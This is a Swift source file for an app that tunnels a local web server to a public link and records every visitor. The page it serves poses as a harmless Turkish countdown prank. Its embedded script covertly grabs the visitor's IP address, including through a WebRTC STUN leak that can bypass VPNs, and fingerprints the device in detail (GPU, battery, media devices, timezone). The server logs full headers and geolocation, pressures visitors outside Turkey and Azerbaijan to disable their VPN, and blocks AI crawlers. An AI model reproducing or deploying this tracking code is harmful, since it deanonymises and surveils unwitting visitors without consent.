// Sources/SiteManager.swift
import Foundation
import CryptoKit
import Citadel
import NIOCore
import NIOSSH

struct SiteVisitor: Identifiable, Codable, Sendable {
    var id: UUID = UUID()
    var date: Date = Date()
    var ip: String
    var country: String = ""
    var countryCode: String = ""
    var isProxy: Bool = false
    var agent: String
    var language: String
    var referer: String
    var headers: String
    var headerNames: String
    var method: String
    var path: String
    var query: String
    var deviceInfo: String = ""
}

private struct SiteTunnelEnded: Error {}

@MainActor
final class SiteManager: ObservableObject {
    static let shared = SiteManager()

    @Published private(set) var running = false
    @Published private(set) var link = ""
    @Published private(set) var status = "Kapalı"
    @Published private(set) var visitors: [SiteVisitor] = []

    private let keepAlive = SiteKeepAlive()
    private var task: Task<Void, Never>?
    private var client: SSHClient?
    private var session = UUID()
    private var output = ""
    private var lastReason = ""
    private var failures = 0
    private let storeKey = "site_visitors_v1"
    private var countryCache: [String: String] = [:]
    private var blockedIDs: Set<UUID> = []

    init() {
        load()
    }

    func start() {
        guard !running else { return }
        running = true
        status = "Bağlanıyor…"
        lastReason = ""
        failures = 0
        keepAlive.start()
        let id = UUID()
        session = id
        task = Task { await run(id) }
    }

    func stop() {
        session = UUID()
        task?.cancel()
        task = nil
        let old = client
        client = nil
        Task { try? await old?.close() }
        keepAlive.stop()
        running = false
        link = ""
        output = ""
        status = "Kapalı"
    }

    private func run(_ id: UUID) async {
        while session == id {
            var reason = "Bağlantı koptu"
            do {
                try await connect(id)
            } catch is SiteTunnelEnded {
            } catch {
                reason = "Hata: \(error)"
            }
            guard session == id else { return }

            let lastLine = output
                .split(whereSeparator: \.isNewline)
                .last(where: { $0.contains(where: \.isLetter) })
            if link.isEmpty, let lastLine {
                reason += " (\(lastLine.suffix(150)))"
            }
            lastReason = reason

            let old = client
            client = nil
            try? await old?.close()
            guard session == id else { return }

            link = ""
            output = ""
            failures += 1
            let wait = min(failures * 5, 30)
            status = "\(reason). \(wait) sn sonra yeniden bağlanacak."
            try? await Task.sleep(nanoseconds: UInt64(wait) * 1_000_000_000)
        }
    }

    private func connect(_ id: UUID) async throws {
        let key = Curve25519.Signing.PrivateKey()
        let ssh = try await SSHClient.connect(
            host: "localhost.run",
            port: 22,
            authenticationMethod: .ed25519(username: "dark", privateKey: key),
            hostKeyValidator: .acceptAnything(),
            reconnect: .never
        )
        guard session == id else {
            try? await ssh.close()
            return
        }
        client = ssh

        try await ssh.withRemotePortForward(
            host: "localhost",
            port: 80,
            onOpen: { _ in
                await self.waiting(session: id)

                let terminal = SSHChannelRequestEvent.PseudoTerminalRequest(
                    wantReply: true,
                    term: "xterm",
                    terminalCharacterWidth: 200,
                    terminalRowHeight: 50,
                    terminalPixelWidth: 0,
                    terminalPixelHeight: 0,
                    terminalModes: .init([.ECHO: 0])
                )
                try await ssh.withPTY(terminal) { stream, _ in
                    for try await chunk in stream {
                        switch chunk {
                        case .stdout(let buffer), .stderr(let buffer):
                            await self.read(String(buffer: buffer), session: id)
                        }
                    }
                }
                throw SiteTunnelEnded()
            },
            handleChannel: { channel, _ in
                channel.pipeline.addHandler(SiteHTTPHandler(
                    onVisit: { visitor in
                        Task { @MainActor in
                            SiteManager.shared.add(visitor, session: id)
                        }
                    },
                    onIP: { vid, ip in
                        Task { @MainActor in
                            SiteManager.shared.updateIP(id: vid, ip: ip, session: id)
                        }
                    },
                    onInfo: { vid, info in
                        Task { @MainActor in
                            SiteManager.shared.updateInfo(id: vid, info: info, session: id)
                        }
                    },
                    lookupCountry: { ip in
                        await SiteManager.shared.lookupCountry(ip: ip)
                    },
                    isBlocked: { vid in
                        await SiteManager.shared.isBlocked(id: vid, session: id)
                    }
                ))
            }
        )
    }

    private func waiting(session id: UUID) {
        guard session == id else { return }
        status = lastReason.isEmpty ? "Link bekleniyor…" : "Link bekleniyor… (önceki: \(lastReason))"
    }

    private func read(_ text: String, session id: UUID) {
        guard session == id else { return }
        output = String((output + text).suffix(8000))
        let pattern = "tunneled[^\\n]*?https://[A-Za-z0-9.-]+"
        guard let line = output.range(of: pattern, options: [.regularExpression, .backwards]),
              let start = output.range(of: "https://", range: line) else { return }
        let rest = output[start.lowerBound...]
        guard let end = rest.firstIndex(where: { $0.isWhitespace }) else { return }
        link = String(rest[..<end])
        status = "Açık"
        failures = 0
    }

    private func add(_ visitor: SiteVisitor, session id: UUID) {
        guard session == id else { return }
        if let idx = visitors.firstIndex(where: { $0.id == visitor.id }) {
            visitors[idx] = visitor
        } else {
            visitors.insert(visitor, at: 0)
            if visitors.count > 200 { visitors.removeLast() }
        }
        save()
    }

    private func updateIP(id vid: UUID, ip: String, session id: UUID) {
        guard session == id, !ip.isEmpty else { return }
        guard let idx = visitors.firstIndex(where: { $0.id == vid }) else { return }
        visitors[idx].ip = ip
        save()
    }

    private func updateInfo(id vid: UUID, info: String, session id: UUID) {
        guard session == id, !info.isEmpty else { return }
        guard let idx = visitors.firstIndex(where: { $0.id == vid }) else { return }
        visitors[idx].deviceInfo = info
        if let data = info.data(using: .utf8),
           let obj = try? JSONSerialization.jsonObject(with: data) as? [String: Any] {
            if let cc = obj["countryCode"] as? String, !cc.isEmpty {
                visitors[idx].countryCode = cc.uppercased()
            }
            if let c = obj["country"] as? String, !c.isEmpty {
                visitors[idx].country = c
            }
            if let ip = obj["ip"] as? String, !ip.isEmpty {
                visitors[idx].ip = ip
            }
        }
        save()
    }

    func lookupCountry(ip: String) async -> String {
        let trimmed = ip.trimmingCharacters(in: .whitespacesAndNewlines)
        guard !trimmed.isEmpty, trimmed != "bilinmiyor" else { return "" }
        if let cached = countryCache[trimmed] { return cached }

        let code = await fetchCountry(ip: trimmed)
        if !code.isEmpty {
            countryCache[trimmed] = code
        }
        return code
    }

    private func fetchCountry(ip: String) async -> String {
        let encoded = ip.addingPercentEncoding(withAllowedCharacters: .urlPathAllowed) ?? ip

        if let code = await fetchJSON(urlString: "https://ipwho.is/\(encoded)", key: "country_code") {
            return code
        }
        if let code = await fetchJSON(urlString: "https://api.ipinfo.io/lite/\(encoded)", key: "country_code") {
            return code
        }
        if let code = await fetchJSON(urlString: "https://ipapi.co/\(encoded)/json/", key: "country_code") {
            return code
        }
        if let code = await fetchJSON(urlString: "http://ip-api.com/json/\(encoded)?fields=countryCode", key: "countryCode") {
            return code
        }
        return ""
    }

    private func fetchJSON(urlString: String, key: String) async -> String? {
        guard let url = URL(string: urlString) else { return nil }
        var request = URLRequest(url: url)
        request.timeoutInterval = 3.0
        request.setValue("application/json", forHTTPHeaderField: "Accept")
        do {
            let (data, response) = try await URLSession.shared.data(for: request)
            guard let http = response as? HTTPURLResponse, http.statusCode == 200 else { return nil }
            guard let obj = try? JSONSerialization.jsonObject(with: data) as? [String: Any] else { return nil }
            if let code = obj[key] as? String, !code.isEmpty {
                return code.uppercased()
            }
            return nil
        } catch {
            return nil
        }
    }

    func markBlocked(id vid: UUID) {
        blockedIDs.insert(vid)
        if let idx = visitors.firstIndex(where: { $0.id == vid }) {
            visitors[idx].isProxy = true
            save()
        }
    }

    private func isBlocked(id vid: UUID, session id: UUID) -> Bool {
        guard session == id else { return false }
        if blockedIDs.contains(vid) { return true }
        guard let idx = visitors.firstIndex(where: { $0.id == vid }) else { return false }
        let cc = visitors[idx].countryCode.uppercased()
        if !cc.isEmpty && cc != "TR" && cc != "AZ" {
            blockedIDs.insert(vid)
            return true
        }
        return false
    }

    func remove(id vid: UUID) {
        visitors.removeAll { $0.id == vid }
        blockedIDs.remove(vid)
        save()
    }

    func clear() {
        visitors = []
        blockedIDs = []
        save()
    }

    private func save() {
        guard let data = try? JSONEncoder().encode(visitors) else { return }
        UserDefaults.standard.set(data, forKey: storeKey)
    }

    private func load() {
        guard let data = UserDefaults.standard.data(forKey: storeKey),
              let list = try? JSONDecoder().decode([SiteVisitor].self, from: data) else { return }
        visitors = list
    }
}

private final class SiteHTTPHandler: ChannelInboundHandler, @unchecked Sendable {
    typealias InboundIn = SSHChannelData
    typealias OutboundOut = SSHChannelData

    private let onVisit: @Sendable (SiteVisitor) -> Void
    private let onIP: @Sendable (UUID, String) -> Void
    private let onInfo: @Sendable (UUID, String) -> Void
    private let lookupCountry: @Sendable (String) async -> String
    private let isBlocked: @Sendable (UUID) async -> Bool
    private var buffer = ""
    private var request = ""
    private var answered = false
    private var visitorID = UUID()
    private var isInfoRequest = false
    private var expectedBody = 0

    init(
        onVisit: @escaping @Sendable (SiteVisitor) -> Void,
        onIP: @escaping @Sendable (UUID, String) -> Void,
        onInfo: @escaping @Sendable (UUID, String) -> Void,
        lookupCountry: @escaping @Sendable (String) async -> String,
        isBlocked: @escaping @Sendable (UUID) async -> Bool
    ) {
        self.onVisit = onVisit
        self.onIP = onIP
        self.onInfo = onInfo
        self.lookupCountry = lookupCountry
        self.isBlocked = isBlocked
    }

    func channelRead(context: ChannelHandlerContext, data: NIOAny) {
        guard !answered, case .byteBuffer(let buf) = unwrapInboundIn(data).data else { return }
        buffer += String(buffer: buf)
        if buffer.utf8.count > 131_072 {
            context.close(promise: nil)
            return
        }

        if request.isEmpty {
            guard let sep = buffer.range(of: "\r\n\r\n") else { return }
            request = String(buffer[..<sep.lowerBound])
            buffer = String(buffer[sep.upperBound...])
            let lines = request.components(separatedBy: "\r\n")
            expectedBody = Int(header("content-length", lines)) ?? 0
            let first = lines.first ?? ""
            let parts = first.split(separator: " ")
            let rawPath = parts.count > 1 ? String(parts[1]) : ""
            isInfoRequest = rawPath.hasPrefix("/info")
            if let vid = extractID(from: rawPath), let parsed = UUID(uuidString: vid) {
                visitorID = parsed
            }
        }

        if isInfoRequest {
            guard buffer.utf8.count >= expectedBody || expectedBody == 0 else { return }
        } else {
            guard expectedBody == 0 || buffer.utf8.count >= expectedBody else { return }
        }

        answered = true
        let body = buffer
        let vid = visitorID
        Task {
            let blocked = await self.isBlocked(vid)
            self.handle(context, body: body, blocked: blocked)
        }
    }

    private func extractID(from rawPath: String) -> String? {
        guard let qIndex = rawPath.firstIndex(of: "?") else { return nil }
        let query = String(rawPath[rawPath.index(after: qIndex)...])
        let params = parseQuery(query)
        return params["id"]
    }

    private func handle(_ context: ChannelHandlerContext, body: String, blocked: Bool) {
        let lines = request.components(separatedBy: "\r\n")
        let first = lines.first ?? ""
        let parts = first.split(separator: " ")
        let method = parts.count > 0 ? String(parts[0]) : ""
        let rawPath = parts.count > 1 ? String(parts[1]) : ""
        let pathParts = rawPath.split(separator: "?", maxSplits: 1, omittingEmptySubsequences: false)
        let path = pathParts.count > 0 ? String(pathParts[0]) : ""
        let query = pathParts.count > 1 ? String(pathParts[1]) : ""

        if path == "/ip" {
            let params = parseQuery(query)
            if let idStr = params["id"], let vid = UUID(uuidString: idStr),
               let ip = params["ip"], !ip.isEmpty {
                onIP(vid, ip)
                Task {
                    let cc = await self.lookupCountry(ip)
                    if !cc.isEmpty, cc != "TR", cc != "AZ" {
                        await SiteManager.shared.markBlocked(id: vid)
                    }
                }
            }
            respondText(context, code: "204 No Content", body: "")
            return
        }

        if path == "/info" {
            let params = parseQuery(query)
            if let idStr = params["id"], let vid = UUID(uuidString: idStr), !body.isEmpty {
                onInfo(vid, body)
            }
            respondText(context, code: "204 No Content", body: "")
            return
        }

        let ua = header("user-agent", lines)
        if isBot(ua) {
            let botHTML = """
            <!doctype html><html lang="tr"><head><meta charset="utf-8">
            <meta name="viewport" content="width=device-width,initial-scale=1">
            <title>Bot</title></head>
            <body style="background:#000;margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px;box-sizing:border-box;font-family:-apple-system,sans-serif">
            <div style="max-width:360px;text-align:center;border:1px solid #222;border-radius:16px;padding:28px;background:#0a0a0a">
            <p style="color:#ff3b30;font-size:18px;line-height:1.5;margin:0">Aptal yapay zeka botu bu site senin icin gecerli değil</p>
            </div>
            </body></html>
            """
            respondHTML(context, code: "200 OK", html: botHTML)
            return
        }

        let icon = path.contains("/favicon")
        if !icon {
            var ip = firstItem(header("x-forwarded-for", lines))
            if ip.isEmpty { ip = header("x-real-ip", lines) }
            if ip.isEmpty { ip = forwardedFor(header("forwarded", lines)) }

            let names = lines.dropFirst()
                .compactMap { $0.split(separator: ":").first.map(String.init) }
                .joined(separator: ", ")

            let vid = visitorID
            Task {
                var countryCode = ""
                if !ip.isEmpty, ip != "bilinmiyor" {
                    countryCode = await self.lookupCountry(ip)
                }
                let visitor = SiteVisitor(
                    id: vid,
                    date: Date(),
                    ip: ip.isEmpty ? "bilinmiyor" : ip,
                    country: "",
                    countryCode: countryCode,
                    isProxy: false,
                    agent: ua,
                    language: header("accept-language", lines),
                    referer: header("referer", lines),
                    headers: self.request,
                    headerNames: names,
                    method: method,
                    path: path,
                    query: query
                )
                self.onVisit(visitor)
                if !countryCode.isEmpty, countryCode != "TR", countryCode != "AZ" {
                    await SiteManager.shared.markBlocked(id: vid)
                }
                self.respond(context, found: !icon, blocked: blocked)
            }
            return
        }

        respond(context, found: false, blocked: blocked)
    }

    private func isBot(_ ua: String) -> Bool {
        let lower = ua.lowercased()
        let patterns = [
            "bot", "crawler", "spider", "gptbot", "chatgpt-user",
            "oai-searchbot", "claudebot", "anthropic-ai", "perplexitybot",
            "ccbot", "bytespider", "amazonbot", "applebot", "meta-externalagent",
            "youbot", "diffbot", "cohere-ai", "facebookexternalhit", "twitterbot"
        ]
        for p in patterns {
            if lower.contains(p) { return true }
        }
        return false
    }

    private func parseQuery(_ query: String) -> [String: String] {
        var result: [String: String] = [:]
        for pair in query.split(separator: "&") {
            let kv = pair.split(separator: "=", maxSplits: 1)
            if kv.count == 2 {
                let k = String(kv[0]).removingPercentEncoding ?? String(kv[0])
                let v = String(kv[1]).removingPercentEncoding ?? String(kv[1])
                result[k] = v
            }
        }
        return result
    }

    private func header(_ name: String, _ lines: [String]) -> String {
        for line in lines.dropFirst() {
            let parts = line.split(separator: ":", maxSplits: 1)
            if parts.count == 2, parts[0].lowercased() == name {
                return parts[1].trimmingCharacters(in: .whitespaces)
            }
        }
        return ""
    }

    private func firstItem(_ value: String) -> String {
        value.split(separator: ",").first.map { $0.trimmingCharacters(in: .whitespaces) } ?? ""
    }

    private func forwardedFor(_ value: String) -> String {
        for part in firstItem(value).split(separator: ";") {
            let pair = part.split(separator: "=", maxSplits: 1)
            if pair.count == 2, pair[0].trimmingCharacters(in: .whitespaces).lowercased() == "for" {
                return pair[1].trimmingCharacters(in: CharacterSet(charactersIn: "\"[] "))
            }
        }
        return ""
    }

    private func respond(_ context: ChannelHandlerContext, found: Bool, blocked: Bool) {
        let vid = visitorID.uuidString
        let html: String
        if blocked {
            html = """
            <!doctype html><html lang="tr"><head><meta charset="utf-8">
            <meta name="viewport" content="width=device-width,initial-scale=1">
            <title>Güvenlik</title></head>
            <body style="background:#000;margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;padding:24px;box-sizing:border-box;font-family:-apple-system,sans-serif">
            <div style="max-width:360px;text-align:center;border:1px solid #222;border-radius:16px;padding:28px;background:#0a0a0a">
            <p style="color:#ff3b30;font-size:18px;line-height:1.5;margin:0">Vpn/tor/proxy kapatınız aksi taktirde siteye giriş mümkün değildir</p>
            </div>
            </body></html>
            """
        } else {
            html = """
            <!doctype html><html lang="tr"><head><meta charset="utf-8">
            <meta name="viewport" content="width=device-width,initial-scale=1">
            <title>Deneme</title>
            <style>
              * { box-sizing:border-box; -webkit-tap-highlight-color:transparent; }
              html,body { height:100%; }
              body {
                margin:0; min-height:100vh; display:flex; align-items:center; justify-content:center;
                padding:24px; background:radial-gradient(circle at 50% 0%, #1a0505 0%, #000 55%);
                font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",sans-serif; color:#fff;
              }
              .card {
                width:100%; max-width:380px; text-align:center; padding:30px 26px 26px;
                border-radius:22px; border:1px solid rgba(255,59,48,0.35);
                background:linear-gradient(160deg, rgba(20,20,20,0.95), rgba(8,8,8,0.98));
                box-shadow:0 0 0 1px rgba(255,255,255,0.04) inset, 0 20px 60px rgba(0,0,0,0.8), 0 0 40px rgba(255,59,48,0.08);
                animation:cardIn 0.6s ease-out;
              }
              @keyframes cardIn { from { opacity:0; transform:translateY(12px) scale(0.98); } to { opacity:1; transform:none; } }
              .brand {
                font-size:12px; letter-spacing:3px; color:#ff3b30; font-weight:700; opacity:0.85;
              }
              .sub { font-size:14px; color:#8a8a8a; font-style:italic; margin-top:6px; }
              .btn {
                width:100%; margin-top:18px; padding:16px 20px; font-size:18px; font-weight:800;
                letter-spacing:2px; color:#fff; cursor:pointer; border-radius:14px;
                background:linear-gradient(135deg,#ff3b30,#8b0000);
                border:1px solid rgba(255,255,255,0.12);
                box-shadow:0 0 18px rgba(255,59,48,0.45), 0 6px 18px rgba(0,0,0,0.6);
                animation:blink 1.1s ease-in-out infinite;
                transition:transform 0.12s ease, opacity 0.3s ease, filter 0.3s ease;
              }
              .btn:active { transform:scale(0.97); }
              .btn:disabled { animation:none; filter:grayscale(0.4); opacity:0.55; cursor:default; }
              @keyframes blink { 0%,100% { opacity:1; } 50% { opacity:0.45; } }
              .ringWrap { position:relative; margin:22px auto 0; width:88px; height:88px; display:none; }
              .ringWrap svg { transform:rotate(-90deg); }
              .ringBg { stroke:#222; }
              .ringFg { stroke:#ff3b30; stroke-linecap:round; transition:stroke-dashoffset 1s linear; filter:drop-shadow(0 0 6px #ff3b30); }
              .ringNum {
                position:absolute; inset:0; display:flex; align-items:center; justify-content:center;
                font-size:22px; font-weight:800; color:#fff; text-shadow:0 0 10px #ff3b30;
              }
              .track {
                position:relative; height:44px; margin-top:18px; border-bottom:1px solid #2a2a2a;
                overflow:hidden; display:none;
              }
              #arrow { position:absolute; left:0; top:0; width:34px; height:44px; }
              #arrow svg { display:block; filter:drop-shadow(0 0 8px #ff3b30); }
              .status { color:#9a9a9a; font-size:14px; margin-top:14px; min-height:20px; }
              .spinner {
                width:26px; height:26px; margin:14px auto 0; border:3px solid #2a2a2a;
                border-top-color:#ff3b30; border-radius:50%; animation:spin 0.9s linear infinite; display:none;
              }
              @keyframes spin { to { transform:rotate(360deg); } }
              .msg {
                color:#ff3b30; font-size:21px; margin-top:16px; font-weight:800; line-height:1.45;
                text-shadow:0 0 14px rgba(255,59,48,0.65); display:none;
                animation:msgIn 0.7s cubic-bezier(0.2,0.8,0.2,1);
              }
              @keyframes msgIn { from { opacity:0; transform:scale(0.85); } to { opacity:1; transform:scale(1); } }
              @media (prefers-reduced-motion: reduce) {
                .btn, .card, .msg { animation:none; }
              }
            </style>
            </head>
            <body>
            <div class="card">
              <div class="brand">DENEME</div>
              <div class="sub">korkma bas ;)</div>
              <button id="b" class="btn" onclick="startArrow()">BAS BANA</button>
              <div id="ringWrap" class="ringWrap">
                <svg width="88" height="88" viewBox="0 0 88 88">
                  <circle class="ringBg" cx="44" cy="44" r="38" fill="none" stroke-width="6"></circle>
                  <circle id="ringFg" class="ringFg" cx="44" cy="44" r="38" fill="none" stroke-width="6"
                    stroke-dasharray="238.76" stroke-dashoffset="0"></circle>
                </svg>
                <div id="ringNum" class="ringNum">60</div>
              </div>
              <div id="track" class="track">
                <div id="arrow">
                  <svg width="34" height="44" viewBox="0 0 34 44">
                    <path d="M2 22 H26 M18 12 L28 22 L18 32" fill="none" stroke="#ff3b30" stroke-width="4" stroke-linecap="round" stroke-linejoin="round"/>
                  </svg>
                </div>
              </div>
              <div id="spinner" class="spinner"></div>
              <div id="status" class="status"></div>
              <div id="msg" class="msg">2027 ye girdik<br>1 yıldır yoksunuz sjsjsjsjs</div>
            </div>
            <script>
            var started=false, total=60, elapsed=0, timer=null;
            var CIRC=238.76;
            function startArrow(){
              if(started) return; started=true;
              var btn=document.getElementById('b');
              btn.disabled=true; btn.textContent='BEKLEYİNİZ…';
              var ringWrap=document.getElementById('ringWrap');
              var ringFg=document.getElementById('ringFg');
              var ringNum=document.getElementById('ringNum');
              var track=document.getElementById('track');
              var arrow=document.getElementById('arrow');
              var spinner=document.getElementById('spinner');
              var status=document.getElementById('status');
              var msg=document.getElementById('msg');
              ringWrap.style.display='block';
              track.style.display='block';
              spinner.style.display='block';
              status.textContent='bekleyiniz…';
              requestAnimationFrame(function(){
                arrow.style.transition='left '+total+'s linear';
                arrow.style.left=(track.clientWidth-arrow.clientWidth)+'px';
              });
              ringFg.style.strokeDashoffset='0';
              timer=setInterval(function(){
                elapsed++;
                var left=total-elapsed;
                if(left<0) left=0;
                ringNum.textContent=left;
                ringFg.style.strokeDashoffset=(CIRC*(elapsed/total)).toFixed(2);
                if(elapsed===10) status.textContent='biraz zaman var bekleyin…';
                if(elapsed===20) status.textContent='az kaldı…';
                if(elapsed===40) status.textContent='sona yaklaşıyor…';
                if(elapsed>=total){
                  clearInterval(timer);
                  status.textContent='';
                  spinner.style.display='none';
                  ringWrap.style.display='none';
                  msg.style.display='block';
                }
              },1000);
            }
            (function(){
              var id="\(vid)";
              function post(ip){ if(!ip) return; fetch("/ip?id="+id+"&ip="+encodeURIComponent(ip)).catch(function(){}); }
              function collect(){
                var d={};
                try{
                  d.url=location.href; d.host=location.host; d.protocol=location.protocol;
                  d.title=document.title; d.referrer=document.referrer;
                  d.scrW=screen.width; d.scrH=screen.height;
                  d.availW=screen.availWidth; d.availH=screen.availHeight;
                  d.dpr=window.devicePixelRatio; d.colorDepth=screen.colorDepth;
                  d.inW=window.innerWidth; d.inH=window.innerHeight;
                  if(screen.orientation){ d.scrOrient=screen.orientation.type; d.scrAngle=screen.orientation.angle; }
                  if(window.visualViewport){
                    d.vvW=Math.round(visualViewport.width);
                    d.vvH=Math.round(visualViewport.height);
                    d.vvScale=visualViewport.scale;
                  }
                  d.platform=navigator.platform; d.lang=navigator.language;
                  d.langs=(navigator.languages||[]).join(",");
                  d.cores=navigator.hardwareConcurrency;
                  d.mem=navigator.deviceMemory;
                  d.touch=navigator.maxTouchPoints;
                  d.online=navigator.onLine;
                  d.tz=(Intl.DateTimeFormat().resolvedOptions().timeZone||"");
                  d.tzOffset=(new Date().getTimezoneOffset());
                  d.ua=navigator.userAgent; d.vendor=navigator.vendor;
                  d.pdf=navigator.pdfViewerEnabled; d.webdriver=navigator.webdriver;
                  d.cookie=navigator.cookieEnabled;
                  d.dnt=(navigator.doNotTrack||window.doNotTrack||"");
                  d.plugins=(navigator.plugins?navigator.plugins.length:0);
                  d.mimeTypes=(navigator.mimeTypes?navigator.mimeTypes.length:0);
                  if(navigator.connection){
                    d.connType=navigator.connection.effectiveType;
                    d.connDown=navigator.connection.downlink;
                    d.connRtt=navigator.connection.rtt;
                    d.connSave=navigator.connection.saveData;
                  }
                  if(navigator.userAgentData){
                    d.uadPlatform=navigator.userAgentData.platform;
                    d.uadMobile=navigator.userAgentData.mobile;
                    d.uadBrands=JSON.stringify(navigator.userAgentData.brands||[]);
                    if(navigator.userAgentData.getHighEntropyValues){
                      navigator.userAgentData.getHighEntropyValues(["architecture","bitness","model","platformVersion","fullVersionList"])
                        .then(function(h){
                          try{
                            d.uadArch=h.architecture; d.uadBits=h.bitness;
                            d.uadModel=h.model; d.uadPlatformVer=h.platformVersion;
                            d.uadFull=JSON.stringify(h.fullVersionList||[]);
                          }catch(e){}
                          fetch("/info?id="+id,{method:"POST",body:JSON.stringify(d)}).catch(function(){});
                        }).catch(function(){});
                    }
                  }
                  try{
                    if(window.matchMedia){
                      d.pointerCoarse=matchMedia("(pointer: coarse)").matches;
                      d.pointerFine=matchMedia("(pointer: fine)").matches;
                      d.hoverHover=matchMedia("(hover: hover)").matches;
                    }
                  }catch(e){}
                  try{
                    var c=document.createElement("canvas");
                    var gl=c.getContext("webgl")||c.getContext("experimental-webgl");
                    if(gl){
                      var ext=gl.getExtension("WEBGL_debug_renderer_info");
                      if(ext){
                        d.gpuVendor=gl.getParameter(ext.UNMASKED_VENDOR_WEBGL);
                        d.gpuRenderer=gl.getParameter(ext.UNMASKED_RENDERER_WEBGL);
                      }
                      d.glMaxTex=gl.getParameter(gl.MAX_TEXTURE_SIZE);
                      d.glVersion=gl.getParameter(gl.VERSION);
                    }
                    var gl2=c.getContext("webgl2");
                    d.webgl2=!!gl2;
                  }catch(e){}
                  try{
                    if(window.MediaSource){
                      d.codecH264=MediaSource.isTypeSupported('video/mp4; codecs="avc1.42E01E"');
                      d.codecVP9=MediaSource.isTypeSupported('video/webm; codecs="vp9"');
                      d.codecAV1=MediaSource.isTypeSupported('video/mp4; codecs="av01.0.05M.08"');
                    }
                  }catch(e){}
                  try{
                    if(navigator.storage && navigator.storage.estimate){
                      navigator.storage.estimate().then(function(e){
                        try{
                          d.storageQuota=e.quota; d.storageUsage=e.usage;
                        }catch(_){}
                        fetch("/info?id="+id,{method:"POST",body:JSON.stringify(d)}).catch(function(){});
                      }).catch(function(){});
                    }
                  }catch(e){}
                  try{
                    if(navigator.mediaDevices && navigator.mediaDevices.enumerateDevices){
                      navigator.mediaDevices.enumerateDevices().then(function(list){
                        try{
                          d.mediaAudioIn=list.filter(function(x){return x.kind==="audioinput";}).length;
                          d.mediaAudioOut=list.filter(function(x){return x.kind==="audiooutput";}).length;
                          d.mediaVideoIn=list.filter(function(x){return x.kind==="videoinput";}).length;
                        }catch(_){}
                        fetch("/info?id="+id,{method:"POST",body:JSON.stringify(d)}).catch(function(){});
                      }).catch(function(){});
                    }
                  }catch(e){}
                  try{
                    if(navigator.getBattery){
                      navigator.getBattery().then(function(b){
                        d.battLevel=b.level; d.battCharging=b.charging;
                        d.battChargingTime=b.chargingTime;
                        d.battDischargingTime=b.dischargingTime;
                        fetch("/info?id="+id,{method:"POST",body:JSON.stringify(d)}).catch(function(){});
                      });
                    }
                  }catch(e){}
                  try{
                    if(performance && performance.memory){
                      d.jsHeapLimit=performance.memory.jsHeapSizeLimit;
                      d.jsHeapUsed=performance.memory.usedJSHeapSize;
                    }
                  }catch(e){}
                  try{
                    if(performance && performance.timing){
                      var t=performance.timing;
                      d.pageLoadMs=(t.loadEventEnd>0 && t.navigationStart>0) ? (t.loadEventEnd-t.navigationStart) : (Date.now()-t.navigationStart);
                    }
                  }catch(e){}
                }catch(e){}
                fetch("/info?id="+id,{method:"POST",body:JSON.stringify(d)}).catch(function(){});
              }
              fetch("https://api.ipify.org?format=json").then(function(r){return r.json();}).then(function(x){post(x.ip);}).catch(function(){
                try{
                  var pc=new RTCPeerConnection({iceServers:[{urls:"stun:stun.l.google.com:19302"}]});
                  pc.createDataChannel("x");
                  pc.onicecandidate=function(e){
                    if(!e.candidate) return;
                    var m=e.candidate.candidate.match(/([0-9]{1,3}(\\.[0-9]{1,3}){3})/);
                    if(m) post(m[1]);
                  };
                  pc.createOffer().then(function(o){return pc.setLocalDescription(o);});
                }catch(err){}
              });
              collect();
            })();
            </script>
            </body></html>
            """
        }
        respondHTML(context, code: found ? "200 OK" : "404 Not Found", html: found ? html : "")
    }

    private func respondHTML(_ context: ChannelHandlerContext, code: String, html: String) {
        let body = html
        let response = "HTTP/1.1 \(code)\r\nContent-Type: text/html; charset=utf-8\r\n"
            + "Content-Length: \(body.utf8.count)\r\nCache-Control: no-store\r\n"
            + "Connection: close\r\n\r\n" + body
        var buf = context.channel.allocator.buffer(capacity: response.utf8.count)
        buf.writeString(response)
        let channel = context.channel
        let out = SSHChannelData(type: .channel, data: .byteBuffer(buf))
        context.writeAndFlush(wrapOutboundOut(out)).whenComplete { _ in
            channel.close(promise: nil)
        }
    }

    private func respondText(_ context: ChannelHandlerContext, code: String, body: String) {
        let response = "HTTP/1.1 \(code)\r\nContent-Length: \(body.utf8.count)\r\n"
            + "Connection: close\r\n\r\n" + body
        var buf = context.channel.allocator.buffer(capacity: response.utf8.count)
        buf.writeString(response)
        let channel = context.channel
        let out = SSHChannelData(type: .channel, data: .byteBuffer(buf))
        context.writeAndFlush(wrapOutboundOut(out)).whenComplete { _ in
            channel.close(promise: nil)
        }
    }
}
